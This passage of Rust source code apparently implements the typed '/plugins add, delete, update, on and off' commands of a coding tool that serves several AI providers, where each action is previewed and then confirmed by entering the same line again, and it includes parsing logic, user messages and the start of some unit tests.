//! `/plugins add`, `delete`, `update`, `on` and `off` as typed lines, for where there is no full screen:
//! what a line does is shown first, and done once the same line is entered again.

use std::collections::BTreeSet;
use std::sync::atomic::Ordering;
use std::path::Path;

use kael_approval::domain::visible_text::visible;
use kael_backend::infrastructure::mcp_list::{Place, Provider};
use kael_backend::infrastructure::plugin_add::{self, folder_there, is_a_place, is_another_link, Found, Offer, Stop, ToAdd, ADDS_TO, WHICH_LINKS};
use kael_backend::infrastructure::plugin_list::{Held, Listed, State};

use super::plugin_host::{its_rows, waits_for, Plugins, COMMENTS_GONE};
use crate::command::{as_typed, unquoted};
use crate::render::look::Look;
use crate::render::truncate_to_width;
use crate::views::mcp_picker::in_a_row;
use crate::views::page::wrapped;
use crate::views::plugin_screen::{cannot_add_to, delete_text, is_typed, matching, missing_in, not_installed, offer_text, update_text, PluginHost, Shelf, GROKS_COMMENTS, NO_AI};

/// The most plugins that are named where words match more than one.
const MOST_NAMED: usize = 20;
/// What the marks of what these lines showed start with.
const SHOWN: &str = "plugin to change ";

/// What a line is about: `/plugins add [place] [name or words] [ai…]`.
#[derive(Debug, Clone, Default, PartialEq)]
pub(super) struct Line {
    /// The repository or folder to look in.
    pub place: Option<String>,
    pub words: String,
    /// The AIs that it is for, when not for all.
    pub only: Vec<Provider>,
}

/// What came of it.
#[derive(Debug, PartialEq)]
pub(super) enum Typed {
    Done(String),
    /// To read first: what is shown, what to do then, and with its mark the AIs `to` which the same line
    /// does it then.
    ToRead { page: String, end: String, to: Vec<Provider>, mark: Option<String> },
}

/// What a line does with a plugin.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(super) enum Does {
    Add,
    Delete,
    Update,
    Turn(bool),
}

impl Does {
    /// What the line `words` after `/plugins` does, when no plugin of the person's own is called so.
    pub fn in_line(shelf: &Shelf, words: &str) -> Option<Self> {
        Self::named(words.split_whitespace().next()?).filter(|_| !shelf.has_own(words))
    }

    pub fn named(word: &str) -> Option<Self> {
        Some(match word.to_ascii_lowercase().as_str() {
            "add" | "install" => Self::Add,
            "delete" | "remove" | "uninstall" => Self::Delete,
            "update" => Self::Update,
            "on" | "enable" => Self::Turn(true),
            "off" | "disable" => Self::Turn(false),
            _ => return None,
        })
    }

    /// What is said while it is looked at.
    pub fn label(self) -> &'static str {
        match self {
            Self::Add => "getting the plugin",
            Self::Update => "getting the newest version",
            Self::Delete | Self::Turn(_) => "looking at the plugin",
        }
    }

    /// How to go on after the list, where no plugin is named and the list doesn't say it itself.
    pub fn how(self) -> Option<&'static str> {
        Some(match self {
            Self::Add => return None,
            Self::Delete => "/plugins delete <name> deletes one",
            Self::Update => "/plugins update <name> updates one",
            Self::Turn(true) => "/plugins on <name> turns one on",
            Self::Turn(false) => "/plugins off <name> turns one off",
        })
    }

    pub fn question(self) -> &'static str {
        match self {
            Self::Add => "Add it",
            Self::Delete => "Delete it",
            Self::Update => "Update it",
            Self::Turn(true) => "Turn it on",
            Self::Turn(false) => "Turn it off",
        }
    }

    pub fn whom(self) -> &'static str {
        match self {
            Self::Add => "to",
            Self::Delete => "from",
            Self::Update | Self::Turn(_) => "in",
        }
    }
}

/// Take what these lines showed out of `shown`: a yes is for one time.
pub(super) fn forget(shown: &mut BTreeSet<String>) {
    shown.retain(|mark| !mark.starts_with(SHOWN));
}

fn mark_of_update(version: &str, of: &[Provider]) -> String {
    format!("{SHOWN}{version} in {} update", names(of))
}

pub(super) fn names(providers: &[Provider]) -> String {
    in_a_row(&providers.iter().map(|provider| provider.name().to_string()).collect::<Vec<_>>())
}

impl Line {
    /// `is_there`: whether a folder is; its name can have spaces.
    pub fn read(typed: &str, is_there: impl Fn(&str) -> bool) -> Self {
        let words: Vec<&str> = typed.split_whitespace().collect();
        let place = words.first().is_some_and(|first| is_a_place(first)).then(|| (1..=words.len()).rev().find(|end| is_there(&words[..*end].join(" "))).unwrap_or(1));
        let (place, mut rest) = (place.map(|end| words[..end].join(" ")), words[place.unwrap_or(0)..].to_vec());
        let mut only = Vec::new();
        while let Some(provider) = rest.last().and_then(|word| Provider::named(word)).filter(|_| place.is_some() || rest.len() > 1) {
            only.insert(0, provider);
            rest.pop();
        }
        Self { place, words: unquoted(&rest.join(" ")).into(), only }
    }

    pub fn of(typed: &str, home: Option<&Path>, dir: &Path) -> Self {
        Self::read(typed, |folder| folder_there(folder, home, dir).is_some())
    }

    /// The line as it is typed, after what it does.
    fn shown(&self) -> String {
        let only = self.only.iter().map(|provider| provider.name());
        let ends_as_an_ai = self.words.split(' ').next_back().and_then(Provider::named).is_some();
        let words = if ends_as_an_ai { as_typed(&self.words) } else { self.words.clone() };
        let words = self.place.iter().map(String::as_str).chain([words.as_str()]).chain(only).filter(|word| !word.is_empty());
        visible(&words.collect::<Vec<_>>().join(" "))
    }
}

/// `line` in a marketplace with these `offers`: a plugin there can have the name of an AI.
fn read_there(line: &Line, offers: &[Offer]) -> Line {
    match line.only.as_slice() {
        [one] if line.words.is_empty() && offers.iter().any(|offer| offer.name == one.name()) => Line { words: one.name().into(), only: Vec::new(), ..line.clone() },
        _ => line.clone(),
    }
}

/// The one of `offers` that `line` names, or `None` when it names none of them.
fn named<'a>(offers: &'a [Offer], line: &Line) -> Result<Option<&'a Offer>, String> {
    let is_for = |offer: &&Offer| line.only.is_empty() || line.only.iter().any(|provider| offer.is_for(*provider));
    let all: Vec<&Offer> = offers.iter().filter(|offer| offer.name == line.words || offer.id() == line.words).collect();
    let fit: Vec<&Offer> = all.iter().copied().filter(is_for).collect();
    let mut ids: Vec<String> = fit.iter().map(|offer| offer.id()).collect();
    ids.dedup();
    match (fit.as_slice(), ids.as_slice()) {
        ([], _) => Ok(all.first().copied()),
        ([one], _) => Ok(Some(one)),
        (_, [id]) => Err(format!("two marketplaces are called {}. Name the AI that it is for too, like /plugins add {id} {}", fit[0].marketplace, ADDS_TO[0].name())),
        _ => Err(format!("more than one marketplace has {}. Name one: {}", visible(&line.words), ids.join(", "))),
    }
}

impl Plugins {
    pub fn typed(&self, does: Does, shelf: &Shelf, line: &Line, shown: &BTreeSet<String>, stop: &Stop, on: (usize, &Look)) -> Result<Typed, String> {
        let done = match does {
            Does::Add => return self.typed_add(shelf, line, shown, stop, on),
            Does::Delete => self.typed_delete(shelf, line, shown, stop, on),
            Does::Update => self.typed_update(shelf, line, shown, stop, on),
            Does::Turn(is_on) => self.typed_turn(shelf, line, is_on, shown, stop, on),
        };
        with_unread(shelf, line, done)
    }

    /// Update the plugin of `line`, or show first what changes.
    fn typed_update(&self, shelf: &Shelf, line: &Line, shown: &BTreeSet<String>, stop: &Stop, (width, lk): (usize, &Look)) -> Result<Typed, String> {
        if let Some(why) = self.closed() {
            return Err(why);
        }
        let plugin = the_one(shelf, line)?;
        if let Some(why) = missing_in(plugin, &line.only) {
            return Err(why);
        }
        if let Some(why) = plugin_add::stays_at_its_version(&self.sources(), plugin, &line.only) {
            return Err(why);
        }
        let newest = self.newest_of(plugin, Some(&line.words), &shelf.plugins, stop)?;
        let (page, of) = update_text(shelf, &newest, plugin, &line.only, width, lk);
        if let Some(said) = is_the_newest_already(plugin, line, &newest) {
            return said.map(Typed::Done);
        }
        if newest.of.is_empty() {
            return Ok(Typed::Done(page));
        }
        let mark = mark_of_update(&newest.plugin.version(), &of);
        if !of.is_empty() && shown.contains(&mark) {
            let behind: Vec<(Provider, Option<&str>)> = newest.of.iter().filter(|one| line.only.is_empty() && !of.contains(&one.was.provider)).map(|one| (one.was.provider, one.why_not.as_deref())).collect();
            let left = left_behind(&behind, &line.words);
            return self.bring(&newest, &of, stop).line.map(|said| Typed::Done(format!("{said}{left}"))).map_err(|why| format!("{why}{left}"));
        }
        let others: Vec<&str> = newest.of.iter().filter(|one| one.why_not.is_none()).map(|one| one.was.provider.name()).collect();
        let end = if of.is_empty() && !others.is_empty() { lk.decide(&format!("To update it in {}, name the AI: /plugins update {} {}", in_a_row(&others.iter().map(ToString::to_string).collect::<Vec<_>>()), line.words, others[0])) } else if of.is_empty() { String::new() } else { lk.faint(&format!("That is what you would say yes to. If you trust it, enter the same line again to update it in {}: /plugins update {}", names(&of), line.shown())) };
        Ok(Typed::ToRead { page, end, mark: (!of.is_empty()).then_some(mark), to: of })
    }

    /// Turn the plugin of `line` off, or on: what it runs is shown before that.
    fn typed_turn(&self, shelf: &Shelf, line: &Line, on: bool, shown: &BTreeSet<String>, stop: &Stop, (width, lk): (usize, &Look)) -> Result<Typed, String> {
        let plugin = the_one(shelf, line)?;
        let name = visible(&plugin.name);
        if plugin.pack.is_some() {
            return Err(format!("{name} is a pack of Kael's own, which is on as long as it is there"));
        }
        let is_an_id = is_by_id(plugin, line);
        let its: Vec<&Held> = plugin.held.iter().filter(|held| (line.only.is_empty() || line.only.contains(&held.provider)) && (!is_an_id || is_typed(&held.id, &line.words))).collect();
        let (can, cannot): (Vec<&Held>, Vec<&Held>) = its.iter().copied().partition(|held| plugin_add::stays_as_it_is(plugin, held, &shelf.plugins).is_none());
        let mut ids: Vec<&str> = can.iter().map(|held| held.id.as_str()).filter(|id| id.contains('@')).collect();
        ids.dedup();
        if ids.len() > 1 {
            return Err(format!("you have more than one plugin called {name}. Name one: {}", visible(&ids.join(", "))));
        }
        let missing = line.only.iter().filter(|provider| !its.iter().any(|held| held.provider == **provider)).map(|provider| format!("{} doesn't have {name}.", provider.name()));
        let why = |held: &Held| Some(format!("{}: {}.", held.provider.name(), plugin_add::stays_as_it_is(plugin, held, &shelf.plugins)?));
        let goes_along = cannot.iter().copied().find(|held| held.through_claude && line.only.contains(&held.provider) && can.iter().any(|other| other.provider == Provider::Claude));
        let left = cannot.iter().filter(|held| goes_along.is_none_or(|along| along.provider != held.provider)).filter(|held| !line.only.is_empty() || can.is_empty() || on && plugin_add::stays_as_it_is(plugin, held, &[]).is_none()).filter_map(|held| why(held));
        let mut left: Vec<String> = missing.chain(left).collect();
        let mut is_along = goes_along.is_some_and(|held| plugin_add::is_on(held) == on);
        let wanted: Vec<(Provider, bool)> = can.iter().filter(|held| plugin_add::is_on(held) != on).map(|held| (held.provider, on)).collect();
        let to: Vec<Provider> = wanted.iter().map(|(provider, _)| *provider).collect();
        let said = match () {
            () if can.is_empty() => return Err(left.join(" ")),
            () if wanted.is_empty() => {
                let waits: String = waits_for(&plugin.name, &can).iter().filter(|_| on).map(|said| format!(" {said}")).collect();
                format!("{name} is {} already in {}.{waits}", if on { "on" } else { "off" }, names(&can.iter().copied().chain(goes_along.filter(|_| is_along)).map(|held| held.provider).collect::<Vec<_>>()))
            }
            () => {
                let versions: Vec<String> = can.iter().map(|held| format!("{:?}", (&held.id, &held.version, held.files.as_ref().map(|files| &files.parts)))).collect();
                let mark = format!("{SHOWN}{versions:?} on in {}", names(&to));
                if on && !shown.contains(&mark) {
                    let end = lk.faint(&format!("Enter the same line again to turn it on in {}: /plugins on {}", names(&to), line.shown()));
                    let groks = wrapped(GROKS_COMMENTS, width, |l| lk.secondary(l)).into_iter().filter(|_| to.contains(&Provider::Grok) && self.groks_comments() > 0);
                    let page = std::iter::once(shelf.text(&line.words, width, lk)).chain(groks).collect::<Vec<_>>().join("\n");
                    return Ok(Typed::ToRead { page, end, to, mark: Some(mark) });
                }
                let before = self.groks_comments();
                let came = self.turn_in(plugin, &wanted, stop);
                let lost = if !on && self.groks_comments() < before { COMMENTS_GONE } else { "" };
                let now = its_rows(&came.shelf, plugin).into_iter().find_map(|row| row.by(Provider::Grok));
                is_along = now.is_some_and(|held| plugin_add::is_on(held) == on);
                came.line.map(|said| said + lost).map_err(|why| why + lost)?
            }
        };
        left.extend(goes_along.filter(|_| !is_along).and_then(why));
        let goes_on = !on && left.is_empty() && !can.is_empty() && cannot.iter().any(|held| held.provider == Provider::Antigravity);
        let stays = if goes_on { format!(" Antigravity goes on using it, if it is on there: run agy plugin disable {name}") } else { String::new() };
        if left.is_empty() { Ok(Typed::Done(said + &stays)) } else { Err(format!("{} {said}", left.join(" "))) }
    }

    /// Add the plugin of `line`, or show it first. `shown`: the marks of what the person has read.
    pub fn typed_add(&self, shelf: &Shelf, line: &Line, shown: &BTreeSet<String>, stop: &Stop, (width, lk): (usize, &Look)) -> Result<Typed, String> {
        if let Some(why) = self.closed() {
            return Err(why);
        }
        if let Some(why) = cannot_add_to(&line.only, &shelf.providers) {
            return Err(why);
        }
        if line.words.split_whitespace().any(is_another_link) {
            return Err(WHICH_LINKS.into());
        }
        let (offers, problems, without_openais) = match &line.place {
            Some(place) => match plugin_add::look_in(place, self.home.as_deref(), &self.dir, &shelf.plugins, stop)? {
                Found::Plugin(plugin) => return self.put_or_show(shelf, *plugin, line, shown, stop, (width, lk)),
                Found::Marketplace(marketplace) => (marketplace.offers, Vec::new(), None),
            },
            None => {
                let all = plugin_add::all(&self.sources(), stop);
                (all.found.into_iter().flat_map(|marketplace| marketplace.offers).collect(), all.problems, all.without_openais)
            }
        };
        if stop.load(Ordering::Relaxed) {
            return Err("you stopped it. Nothing is added".into());
        }
        let line = &read_there(line, &offers);
        if let Some(offer) = named(&offers, line)? {
            let mut plugin = plugin_add::read_offer(offer, &shelf.plugins, stop)?;
            problems.into_iter().filter(|why| why.starts_with(&format!("{}: ", offer.marketplace))).for_each(|why| plugin.note(None, why));
            return self.put_or_show(shelf, plugin, line, shown, stop, (width, lk));
        }
        let found = matching(&offers, &line.words);
        if found.is_empty() {
            return Err(none_matches(line, &problems, without_openais));
        }
        let mut rows: Vec<String> = found.iter().take(MOST_NAMED).map(|offer| truncate_to_width(&format!("{}  {}", offer.name, visible(&offer.description)), width)).collect();
        if found.len() > MOST_NAMED {
            rows.push(lk.faint(&format!("and {} more", found.len() - MOST_NAMED)));
        }
        rows.extend(problems.iter().map(|why| lk.decide(&visible(why))));
        let place = line.place.as_ref().map(|place| format!("{} ", visible(place))).unwrap_or_default();
        let end = lk.faint(&format!("/plugins add {place}<name> shows one before it is added"));
        Ok(Typed::ToRead { page: rows.join("\n"), end, to: Vec::new(), mark: None })
    }

    fn put_or_show(&self, shelf: &Shelf, plugin: ToAdd, line: &Line, shown: &BTreeSet<String>, stop: &Stop, (width, lk): (usize, &Look)) -> Result<Typed, String> {
        let plugin = self.with_clashes(plugin);
        let (skipped, can): (Vec<Provider>, Vec<Provider>) = plugin.takers().filter(|provider| shelf.providers.contains(provider)).partition(|provider| shelf.unreadable.contains(provider));
        let to: Vec<Provider> = can.iter().copied().filter(|provider| line.only.is_empty() || line.only.contains(provider)).collect();
        let wanted: Vec<Provider> = if line.only.is_empty() { shelf.providers.clone() } else { line.only.clone() };
        let skipped: Vec<Provider> = skipped.into_iter().filter(|provider| wanted.contains(provider)).collect();
        let missing = not_installed(&line.only, &shelf.providers).map(|why| format!("{why}. ")).unwrap_or_default();
        let left = if skipped.is_empty() { missing.clone() } else { format!("{missing}{}. Nothing is added to {}. ", shelf.unread().collect::<Vec<_>>().join(". "), names(&skipped)) };
        let but_for = |said: String| if left.is_empty() { Ok(Typed::Done(said)) } else { Err(format!("{left}{said}")) };
        let its = |provider: &Provider| shelf.plugins.iter().filter(|listed| listed.place == Place::Everywhere).find_map(|listed| listed.by(*provider).filter(|held| is_that(&plugin, listed, held)));
        let all: Vec<&Held> = wanted.iter().filter_map(its).collect();
        let is_all = all.len() == wanted.iter().filter(|provider| shelf.providers.contains(provider)).count();
        if to.is_empty() && !all.is_empty() && (is_all || line.only.is_empty() && can.is_empty()) {
            let name = visible(&plugin.offer.name);
            let having: Vec<Provider> = all.iter().filter(|held| without_files(held).is_none()).map(|held| held.provider).collect();
            let gone: Vec<String> = all.iter().filter_map(|held| Some(format!("{} has {name}, but {}", held.provider.name(), visible(without_files(held)?)))).collect();
            if having.is_empty() {
                return Err(format!("{left}{}", gone.join(". ")));
            }
            let has_kaels = shelf.plugins.iter().flat_map(|listed| &listed.held).any(|held| held.id == plugin.offer.id());
            let called = if plugin.offer.marketplace == plugin_add::KAELS && has_kaels { "a plugin that you added in Kael called " } else { "" };
            let is_off = shelf.plugins.iter().flat_map(|listed| &listed.held).any(|held| held.id == plugin.offer.id() && having.contains(&held.provider) && held.is_off_elsewhere());
            let off = if is_off { format!(", but off in your other projects. To turn it on there: /plugins on {}", visible(&plugin.offer.name)) } else { String::new() };
            let there = format!("{called}{name} is there already in {}{off}. To get the newest: /plugins update {name}", names(&having));
            return if gone.is_empty() { but_for(there) } else { Err(format!("{left}{}. {there}", gone.join(". "))) };
        }
        let mark = format!("{SHOWN}{} to {}", plugin.version(), names(&to));
        if !to.is_empty() && shown.contains(&mark) {
            return self.put(&plugin, &to, stop).line.map_err(|why| format!("{left}{why}")).and_then(but_for);
        }
        let end = match () {
            () if !to.is_empty() => lk.faint(&format!("That is what you would say yes to. If you trust it, enter the same line again to add it to {}: /plugins add {}", names(&to), line.shown())),
            () if !can.is_empty() => {
                let here: Vec<Provider> = line.only.iter().filter(|provider| shelf.providers.contains(provider)).copied().collect();
                lk.decide(&format!("{missing}{} can't take it, but {} can.", names(&here), names(&can)))
            }
            () if shelf.providers.is_empty() => lk.decide(NO_AI),
            () => lk.decide(&format!("{missing}No AI that you have can take it.")),
        };
        let page = offer_text(shelf, &plugin, if line.only.is_empty() { &shelf.providers } else { &line.only }, width, lk);
        let not_there = if to.is_empty() || shelf.is_in_shell { Vec::new() } else { wrapped(missing.trim_end(), width, |l| lk.decide(l)) };
        let groks = if shelf.loses_groks_comments(&to) { wrapped(GROKS_COMMENTS, width, |l| lk.secondary(l)) } else { Vec::new() };
        let page = std::iter::once(page).chain(not_there.into_iter().filter(|row| !row.is_empty())).chain(groks).collect::<Vec<_>>().join("\n");
        Ok(Typed::ToRead { page, end, mark: (!to.is_empty()).then_some(mark), to })
    }

    /// Delete the plugin of `line`, by its name or by what an AI calls it, or say first what goes.
    pub fn typed_delete(&self, shelf: &Shelf, line: &Line, shown: &BTreeSet<String>, stop: &Stop, (width, lk): (usize, &Look)) -> Result<Typed, String> {
        let (plugin, from) = to_delete(shelf, line)?;
        let ids: Vec<&str> = plugin.held.iter().filter(|held| from.contains(&held.provider)).map(|held| held.id.as_str()).collect();
        let mark = format!("{SHOWN}{} {:?} {ids:?} from {}", plugin.name, plugin.place, names(&from));
        if shown.contains(&mark) {
            return self.delete_from(plugin, &from, stop).line.map(Typed::Done);
        }
        let end = lk.faint(&format!("Enter the same line again to delete it: /plugins delete {}", line.shown()));
        Ok(Typed::ToRead { page: delete_text(shelf, plugin, &from, width, lk), end, mark: Some(mark), to: from })
    }
}

/// That no plugin matches `line`, with what could not be searched, each a sentence.
fn none_matches(line: &Line, problems: &[String], without_openais: Option<&str>) -> String {
    let missing = if problems.is_empty() { String::new() } else { format!(". Not every marketplace could be read: {}", problems.join("; ").trim_end_matches('.')) };
    let openais = without_openais.map(|why| format!(". {}", why.trim_end_matches('.'))).unwrap_or_default();
    format!("no plugin matches “{}”{missing}{openais}{}", visible(&line.words), or_from_elsewhere(line))
}

/// How to add one that is in no marketplace that was searched, as a plugin's page can name one.
fn or_from_elsewhere(line: &Line) -> String {
    let there = Line { place: Some("owner/repo".into()), ..line.clone() };
    if line.place.is_some() || line.words.is_empty() { String::new() } else { format!(". One from elsewhere is added by its repository or folder too, like /plugins add {}", there.shown()) }
}

/// What to say of the AIs that an update left at the version that they have, each with why it can't have the
/// newest one. One without a reason was left out, because it can have another plugin of that name.
fn left_behind(of: &[(Provider, Option<&str>)], words: &str) -> String {
    let one = |(provider, why): &(Provider, Option<&str>)| match why {
        Some(why) => format!(" {} keeps the version that it has: {}.", provider.name(), visible(why).trim_end_matches('.')),
        None => format!(" {0} keeps the one that it has, which can be another plugin of the same name. To update it too: /plugins update {1} {0}", provider.name(), visible(words)),
    };
    of.iter().map(one).collect()
}

/// Why a copy whose files are gone isn't of use, as its page says it.
fn without_files(held: &Held) -> Option<&str> {
    match &held.state {
        _ if held.files.is_some() => None,
        State::NeedsYes(why) | State::Broken(why) => Some(why),
        State::Off => Some("it is off there, and its files are missing"),
        _ => None,
    }
}

/// Whether `held` in `listed` is the `plugin` that is to be added. An AI that names no marketplace has it where
/// its copy is the same as one from there, or where nobody has one from a marketplace, as what was read.
fn is_that(plugin: &ToAdd, listed: &Listed, held: &Held) -> bool {
    let id = plugin.offer.id();
    let from_a_market: Vec<&Held> = listed.held.iter().filter(|other| !other.through_claude && other.id.contains('@')).collect();
    let is_as_read = || plugin.of.iter().filter_map(|(provider, of)| Some((*provider, of.as_ref().ok()?))).any(|(provider, of)| {
        plugin_add::is_the_same(held, &Held { provider, id: plugin.offer.name.clone(), files: Some(of.files.clone()), ..held.clone() })
    });
    held.id == id || plugin.is_called_as(held) && if from_a_market.is_empty() { is_as_read() } else { from_a_market.iter().any(|other| other.id == id && plugin_add::is_the_same(held, other)) }
}

/// What came of `line`, with what the list couldn't read, unless the line only names AIs that are known to have
/// the plugin: another one can have it too, and it stays as it is there. The note goes first, since what is said
/// can end with a command.
fn with_unread(shelf: &Shelf, line: &Line, done: Result<Typed, String>) -> Result<Typed, String> {
    let all = shelf.called(&line.words);
    let is_known = |provider: &Provider| all.iter().any(|plugin| plugin.by(*provider).is_some());
    let unread: Vec<&str> = shelf.unread().collect();
    if unread.is_empty() || !line.only.is_empty() && line.only.iter().all(is_known) || all.iter().any(|plugin| plugin.pack.is_some()) {
        return done;
    }
    match done {
        Ok(Typed::Done(said)) => Err(format!("{}. {}", unread.join(". "), said.trim_end())),
        Err(why) if !line.only.is_empty() && !all.is_empty() => Err(format!("{}. {}.", why.trim_end_matches('.'), unread.join(". "))),
        done => done,
    }
}

/// That none is called `name`, with what the list couldn't read: it can be in there.
fn none_called(shelf: &Shelf, name: &str) -> String {
    let unread = shelf.unread().map(|note| format!(". {note}")).collect::<String>();
    format!("there is no plugin called {name}{unread}")
}

/// What is said where the AIs of `line` have the newest version already: also when another one is off, and
/// its old version stays for that.
fn is_the_newest_already(plugin: &Listed, line: &Line, newest: &plugin_add::ToUpdate) -> Option<Result<String, String>> {
    let name = visible(&plugin.name);
    let is_named = |provider: &Provider| line.only.is_empty() || line.only.contains(provider);
    let has = |provider: &Provider| plugin.by(*provider).is_some_and(|held| !held.through_claude);
    let waits: Vec<Provider> = plugin.held.iter().filter(|held| is_named(&held.provider) && held.is_held_back()).map(|held| held.provider).collect();
    let is_left = newest.of.iter().any(|one| is_named(&one.was.provider));
    let is_left_off = |one: &plugin_add::Update| one.why_not.is_some() && one.was.state == State::Off;
    let on: Vec<Provider> = plugin.held.iter().filter(|held| !held.through_claude && held.state != State::Off).map(|held| held.provider).collect();
    match () {
        () if !waits.is_empty() && !is_left => Some(Err(format!("{name} is the newest version already in {}, but Kael keeps it off there until you say yes to it: /plugins {}", names(&waits), visible(&crate::command::as_typed(&plugin.name))))),
        () if !line.only.is_empty() && !is_left && line.only.iter().all(has) => Some(Ok(format!("{name} is the newest version already in {}.", names(&line.only)))),
        () if is_left && line.only.is_empty() && waits.is_empty() && !on.is_empty() && newest.of.iter().all(is_left_off) => {
            let off: Vec<String> = newest.of.iter().filter_map(|one| Some(format!("{}: {}.", one.was.provider.name(), one.why_not.as_ref()?.trim_end_matches('.')))).collect();
            Some(Ok(format!("{name} is the newest version already in {}. {}", names(&on), off.join(" "))))
        }
        () => None,
    }
}

/// Whether `line` has what an AI calls `plugin`, and not its name.
fn is_by_id(plugin: &Listed, line: &Line) -> bool {
    !is_typed(&plugin.name, &line.words) && plugin.held.iter().any(|held| is_typed(&held.id, &line.words))
}

/// The only plugin that `line` names: one of the person's own before one of the project.
fn the_one<'a>(shelf: &'a Shelf, line: &Line) -> Result<&'a Listed, String> {
    let name = visible(&line.words);
    let all = shelf.called(&line.words);
    let own: Vec<&Listed> = all.iter().copied().filter(|plugin| plugin.place == Place::Everywhere || plugin.pack.is_some()).collect();
    match if own.is_empty() { all } else { own }.as_slice() {
        [] => Err(none_called(shelf, &name)),
        [one] => Ok(one),
        several => {
            let packs = several.iter().filter(|plugin| plugin.pack.is_some()).map(|plugin| format!("{} (Kael's own pack: kael ext)", plugin.name));
            let mut ids: Vec<String> = several.iter().flat_map(|plugin| &plugin.held).filter(|held| held.id.contains('@')).map(|held| held.id.clone()).chain(packs).collect();
            ids.sort_unstable();
            ids.dedup();
            Err(format!("you have more than one plugin called {name}. Name one: {}", visible(&ids.join(", "))))
        }
    }
}

/// What the AIs in `of` call `plugin`, where they name its marketplace.
fn from_markets<'a>(plugin: &'a Listed, of: &[Provider]) -> BTreeSet<&'a str> {
    plugin.held.iter().filter(|held| of.contains(&held.provider)).map(|held| held.id.as_str()).filter(|id| id.contains('@')).collect()
}

/// That the copies of `plugin` in `of` aren't alike, with the lines that delete each: after an update in one AI
/// it can still be the same plugin, but an AI that names no marketplace doesn't say so.
fn one_at_a_time(plugin: &Listed, of: &[Provider], line: &Line) -> String {
    let markets = from_markets(plugin, of);
    let of_a_market = markets.iter().map(|id| {
        let has_it = |provider: &&Provider| plugin.by(**provider).is_some_and(|held| held.id == *id);
        Line { place: None, words: (*id).into(), only: line.only.iter().filter(has_it).copied().collect() }
    });
    let bare = || plugin.held.iter().filter(|held| of.contains(&held.provider) && !held.id.contains('@'));
    let others = bare().map(|held| Line { place: None, words: held.id.clone(), only: vec![held.provider] });
    let lines: Vec<String> = of_a_market.chain(others).map(|line| format!("/plugins delete {}", line.shown())).collect();
    let differs = names(&bare().filter(|held| plugin_add::can_be_another(plugin, held)).map(|held| held.provider).collect::<Vec<_>>());
    format!("{0} isn't the same everywhere: {differs} can have another version, or another plugin called {0}. To delete one: {1}", visible(&plugin.name), lines.join(" or "))
}

/// The plugin that `line` names, and the AIs to delete it from. What an AI calls it names only the
/// copies that are called so: two AIs can have another plugin each under one name.
fn to_delete<'a>(shelf: &'a Shelf, line: &Line) -> Result<(&'a Listed, Vec<Provider>), String> {
    let name = visible(&line.words);
    let all = shelf.called(&line.words);
    let is_an_id = all.iter().any(|plugin| is_by_id(plugin, line));
    let is_wanted = |provider: &Provider| line.only.is_empty() || line.only.contains(provider);
    let is_named = |held: &Held| is_wanted(&held.provider) && (!is_an_id || is_typed(&held.id, &line.words));
    let can = |plugin: &Listed| -> Vec<Provider> { plugin.held.iter().filter(|held| is_named(held) && plugin_add::keeps(plugin, held).is_none()).map(|held| held.provider).collect() };
    let ids = |plugin: &Listed| -> Vec<String> {
        let fit: Vec<&Held> = plugin.held.iter().filter(|held| can(plugin).contains(&held.provider)).collect();
        let named = |held: &&Held| if held.id.contains('@') { held.id.clone() } else { format!("{} {}", held.id, held.provider.name()) };
        let mut ids: Vec<String> = fit.iter().filter(|held| held.id.contains('@') || plugin_add::can_be_another(plugin, held)).map(named).collect();
        ids.dedup();
        if ids.is_empty() { fit.first().map(|held| held.id.clone()).into_iter().collect() } else { ids }
    };
    let fit: Vec<&Listed> = all.iter().copied().filter(|plugin| plugin.pack.is_some() || !can(plugin).is_empty()).collect();
    match fit.as_slice() {
        [plugin] if plugin.pack.is_some() && !line.only.is_empty() => Err(format!("{name} is a pack of Kael's own that works with every AI, so it goes from all of them: /plugins delete {name}")),
        [plugin] if ids(plugin).len() < 2 => Ok((plugin, can(plugin))),
        [plugin] if from_markets(plugin, &can(plugin)).len() < 2 => Err(one_at_a_time(plugin, &can(plugin), line)),
        [] if all.is_empty() => Err(none_called(shelf, &name)),
        [] => {
            let why = |plugin: &&Listed| plugin.held.iter().filter(|held| is_named(held)).find_map(|held| Some(format!("{}: {}", held.provider.name(), plugin_add::keeps(plugin, held)?)));
            Err(all.iter().find_map(why).unwrap_or_else(|| format!("{} {} have {name}", names(&line.only), if line.only.len() > 1 { "don't" } else { "doesn't" })))
        }
        several => {
            let ids: Vec<String> = several.iter().flat_map(|plugin| if plugin.pack.is_some() { vec![format!("{} (Kael's own pack)", plugin.name)] } else { ids(plugin) }).collect();
            Err(format!("you have more than one plugin called {name}. Name one: {}", visible(&ids.join(", "))))
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use kael_testkit::temp_folder::Dir;
    use serde_json::json;

    fn line(place: &str, words: &str, only: &[Provider]) -> Line {
        Line { place: Some(place).filter(|place| !place.is_empty()).map(str::to_string), words: words.into(), only: only.into() }
    }

    #[test]
    fn a_line_names_a_place_a_plugin_and_its_ais() {
        let read = |typed: &str| Line::read(typed, |folder| folder == "/my shop");
        for (typed, wanted) in [
            ("docs", line("", "docs", &[])),
            ("docs codex claude", line("", "docs", &[Provider::Codex, Provider::Claude])),
            ("codex", line("", "codex", &[])),
            ("o/r", line("o/r", "", &[])),
            ("o/r docs codex", line("o/r", "docs", &[Provider::Codex])),
            ("o/r codex", line("o/r", "", &[Provider::Codex])),
            ("/my shop docs", line("/my shop", "docs", &[])),
            ("/my shop codex", line("/my shop", "", &[Provider::Codex])),
            ("/none docs", line("/none", "docs", &[])),
        ] {
            assert_eq!(read(typed), wanted, "{typed}");
            assert_eq!(wanted.shown(), typed);
        }
        for (typed, wanted, shown) in [
            ("\"my kit\"", line("", "my kit", &[]), "my kit"),
            ("'my kit' codex", line("", "my kit", &[Provider::Codex]), "my kit codex"),
            ("\"for codex\" claude", line("", "for codex", &[Provider::Claude]), "\"for codex\" claude"),
            ("o/r \"codex\"", line("o/r", "codex", &[]), "o/r codex"),
        ] {
            assert_eq!((read(typed), wanted.shown()), (wanted, shown.to_string()), "{typed}");
        }
    }

    #[test]
    fn who_keeps_the_old_version_is_said_after_an_update() {
        assert_eq!(left_behind(&[], "docs"), "");
        let said = left_behind(&[(Provider::Codex, Some("it is off there.")), (Provider::Antigravity, None)], "docs");
        assert_eq!(said, " codex keeps the version that it has: it is off there. antigravity keeps the one that it has, which can be another plugin of the same name. To update it too: /plugins update docs antigravity");
    }

    #[test]
    fn what_is_said_where_no_plugin_matches_has_one_full_stop_between_two_sentences() {
